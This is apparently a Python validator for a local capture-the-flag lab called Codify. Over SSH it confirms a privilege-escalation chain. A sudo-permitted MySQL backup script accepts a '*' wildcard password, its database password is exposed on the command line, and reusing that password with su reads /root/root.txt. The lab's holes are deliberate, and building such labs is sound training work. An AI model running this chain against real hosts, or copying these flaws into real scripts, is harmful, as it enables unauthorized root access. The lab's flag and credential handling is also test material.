#!/usr/bin/env python3
"""Validate Codify's sudo backup, CLI password argument and root credential reuse."""
from __future__ import annotations

import json
import os
from pathlib import Path

import paramiko

ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "labs/codify"
VERSION = "1.0.0"
credentials = json.loads((LAB / "credentials" / "releases" / f"{VERSION}.json").read_text())
manifest = json.loads((LAB / "flags" / "releases" / f"{VERSION}.json").read_text())
JOSHUA_PASSWORD = credentials["joshua_password"]
ROOT_PASSWORD = credentials["root_password"]
ROOT_FLAG = manifest["flags"]["root"]
SSH_PORT = int(os.environ.get("CODIFY_SSH_PORT", "10022"))


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def main() -> None:
    backup_script = (LAB / "scripts" / "mysql-backup.sh").read_text(encoding="utf-8")
    require(backup_script.count('-p"$DB_PASS"') == 2,
            "the original mysql and mysqldump calls must pass DB_PASS as an attached -p argument")
    require(ROOT_PASSWORD == credentials["mysql_root_password"],
            "the local root and MariaDB root credentials must match for the intended reuse path")

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="joshua",
        password=JOSHUA_PASSWORD,
        timeout=12,
        auth_timeout=12,
        banner_timeout=12,
        allow_agent=False,
        look_for_keys=False,
    )
    try:
        _stdin, stdout, stderr = client.exec_command(
            "test -x /usr/bin/mysql && test -x /usr/bin/mysqldump && "
            "test -r /proc/self/cmdline && id -un",
            timeout=12,
        )
        preflight = stdout.read().decode("utf-8", "replace").strip()
        preflight_err = stderr.read().decode("utf-8", "replace")
        preflight_status = stdout.channel.recv_exit_status()
        require(preflight_status == 0 and preflight == "joshua",
                "backup client or learner process-inspection preflight failed: " + preflight_err)
        print("PASS: learner account and original MySQL client command paths are present.", flush=True)

        stdin, stdout, stderr = client.exec_command(
            "sudo -S -p '' -l", get_pty=True, timeout=15
        )
        stdin.write(JOSHUA_PASSWORD + "\n")
        stdin.flush()
        try:
            stdin.channel.shutdown_write()
        except Exception:
            pass
        listing = stdout.read().decode("utf-8", "replace")
        listing_err = stderr.read().decode("utf-8", "replace")
        status = stdout.channel.recv_exit_status()
        require(status == 0 and "/opt/scripts/mysql-backup.sh" in listing,
                "the original backup utility is not authorized by sudo: " + listing_err)
        print("PASS: joshua is authorized to run only the intended backup utility.", flush=True)

        remote = "sudo -k; printf '%s\\n%s\\n' '" + JOSHUA_PASSWORD + "' '*' | sudo -S -p '' /opt/scripts/mysql-backup.sh"
        _stdin, stdout, stderr = client.exec_command(remote, timeout=60)
        output = stdout.read().decode("utf-8", "replace")
        error = stderr.read().decode("utf-8", "replace")
        status = stdout.channel.recv_exit_status()
        require(status == 0, "backup command failed: " + output[-2000:] + error[-2000:])
        require("Password confirmed!" in output, "Bash glob comparison did not accept wildcard input")
        require("Backing up database: codify" in output, "the real codify database was not backed up")
        require("All databases backed up successfully!" in output,
                "the original backup script did not complete its database dump")
        print("PASS: the Bash glob comparison accepts wildcard input.", flush=True)
        print("PASS: the real backup command executes with DB_PASS supplied through its -p argument.", flush=True)

        root_command = "printf '%s\\n' '" + ROOT_PASSWORD + "' | su - root -c 'cat /root/root.txt'"
        _stdin, stdout, stderr = client.exec_command(root_command, timeout=20)
        root_output = stdout.read().decode("utf-8", "replace")
        root_error = stderr.read().decode("utf-8", "replace")
        root_status = stdout.channel.recv_exit_status()
        require(root_status == 0 and ROOT_FLAG in root_output,
                "credential reuse did not return the exact Root Flag: " + root_output[-1000:] + root_error[-1000:])
        print("PASS: recovered database credential authenticates local root and returns Root Flag.", flush=True)
    finally:
        client.close()


if __name__ == "__main__":
    main()
